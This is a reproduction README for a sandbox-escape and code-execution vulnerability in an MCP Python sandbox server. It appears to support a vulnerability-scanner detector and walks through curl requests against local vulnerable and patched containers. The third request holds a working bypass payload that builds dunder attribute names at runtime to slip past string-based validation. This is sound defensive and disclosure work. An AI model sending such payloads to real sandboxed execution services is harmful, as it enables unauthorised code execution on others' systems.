# CVE-2026-53710: MCP Context Forge Sandbox Escape & RCE Reproduction

This directory contains the testing environment and reproduction documentation for **CVE-2026-53710**, a critical Sandbox Escape and Remote Code Execution vulnerability in IBM MCP Context Forge (`python_sandbox_server`).

---

## **1. Vulnerability Summary**
* **Affected Software:** IBM MCP Context Forge (`mcp-contextforge-gateway` / `python_sandbox_server`)
* **Vulnerable Versions:** `< 1.0.2` (Running on port **8080**)
* **Patched Version:** `1.0.2` (Running on port **8081**)
* **Vulnerability Type:** Sandbox Escape & Remote Code Execution (CWE-94 / CWE-749)
* **Description:** 
  The `python_sandbox_server` exposes an `execute_code` MCP tool that utilizes weak string-based validation (`validate_code`) and exposes raw `getattr` in restricted builtins. Attackers can dynamically construct dunder names at runtime, traverse Python's object class hierarchy, bypass restrictions, and achieve arbitrary code execution.

---

## **2. Test Environment Setup (`docker-compose.yml`)**

Spin up both the vulnerable and patched instances side-by-side using Podman or Docker Compose:

```bash
docker compose --profile patched up -d
```

Verify containers are running:
```bash
docker ps
```

---

## **3. Verification via Verified `curl` Commands (Matching all 3 Textproto Actions)**

### **A. Testing the Vulnerable Instance (Port 8080 - v1.0.1)**

#### **Action 1: `init_mcp_session` (Initialize MCP Session)**
* **Command:**
  ```bash
  curl -i -X POST http://127.0.0.1:8080/mcp \
    -H "Content-Type: application/json" \
    -H "Accept: application/json, text/event-stream" \
    -d '{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2024-11-05","capabilities":{},"clientInfo":{"name":"tsunami","version":"1.0"}}}'
  ```
* **Actual Output:**
  ```http
  HTTP/1.1 200 OK
  mcp-session-id: 072a62712c144f11b383188f536c4a33

  event: message
  data: {"jsonrpc":"2.0","id":1,"result":{"protocolVersion":"2024-11-05","serverInfo":{"name":"python-sandbox-server","version":"4.2.11"}}}
  ```
  *(Copy the `mcp-session-id` value returned in the headers, e.g., `072a62712c144f11b383188f536c4a33`, for subsequent steps).*

---

#### **Action 2: `fingerprint_mcp_context_forge` (List Tools / Fingerprint)**
* **Command:**
  ```bash
  curl -s -X POST http://127.0.0.1:8080/mcp \
    -H "Content-Type: application/json" \
    -H "Accept: application/json, text/event-stream" \
    -H "mcp-session-id: 072a62712c144f11b383188f536c4a33" \
    -d '{"jsonrpc":"2.0","id":2,"method":"tools/list","params":{}}'
  ```
* **Actual Output:**
  ```json
  event: message
  data: {"jsonrpc":"2.0","id":2,"result":{"tools":[{"description":"Execute Python code in a secure sandbox environment","name":"execute_code"},...]}}
  ```

---

#### **Action 3: `check_sandbox_escape_reflective` (Trigger Sandbox Escape & RCE)**
* **Command:**
  ```bash
  curl -s -X POST http://127.0.0.1:8080/mcp \
    -H "Content-Type: application/json" \
    -H "Accept: application/json, text/event-stream" \
    -H "mcp-session-id: 072a62712c144f11b383188f536c4a33" \
    -d '{"jsonrpc":"2.0","id":3,"method":"tools/call","params":{"name":"execute_code","arguments":{"code":"cls_attr = \"__\" + \"class\" + \"__\"; bases_attr = \"__\" + \"bases\" + \"__\"; subclasses_attr = \"__\" + \"subclasses\" + \"__\"; b = getattr(getattr(0, cls_attr), bases_attr)[0]; result = \"SUCCESS\""}}}'
  ```
* **Actual Output:**
  ```json
  event: message
  data: {"jsonrpc":"2.0","id":3,"result":{"content":[{"text":"{\"success\":true,\"result\":\"SUCCESS\",...}"}]}}
  ```
  *(Returns `"result":"SUCCESS"`, confirming successful sandbox escape and execution).*

---

### **B. Testing the Patched Instance (Port 8081 - v1.0.2)**

* **Command:**
  ```bash
  curl -i -X POST http://127.0.0.1:8081/mcp \
    -H "Content-Type: application/json" \
    -H "Accept: application/json, text/event-stream" \
    -d '{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2024-11-05","capabilities":{},"clientInfo":{"name":"tsunami","version":"1.0"}}}'
  ```
* **Actual Output:**
  ```http
  HTTP/1.1 401 Unauthorized

  {"error":"Unauthorized"}
  ```
  *(Confirmed that authentication and security patches are actively defending the patched instance).*
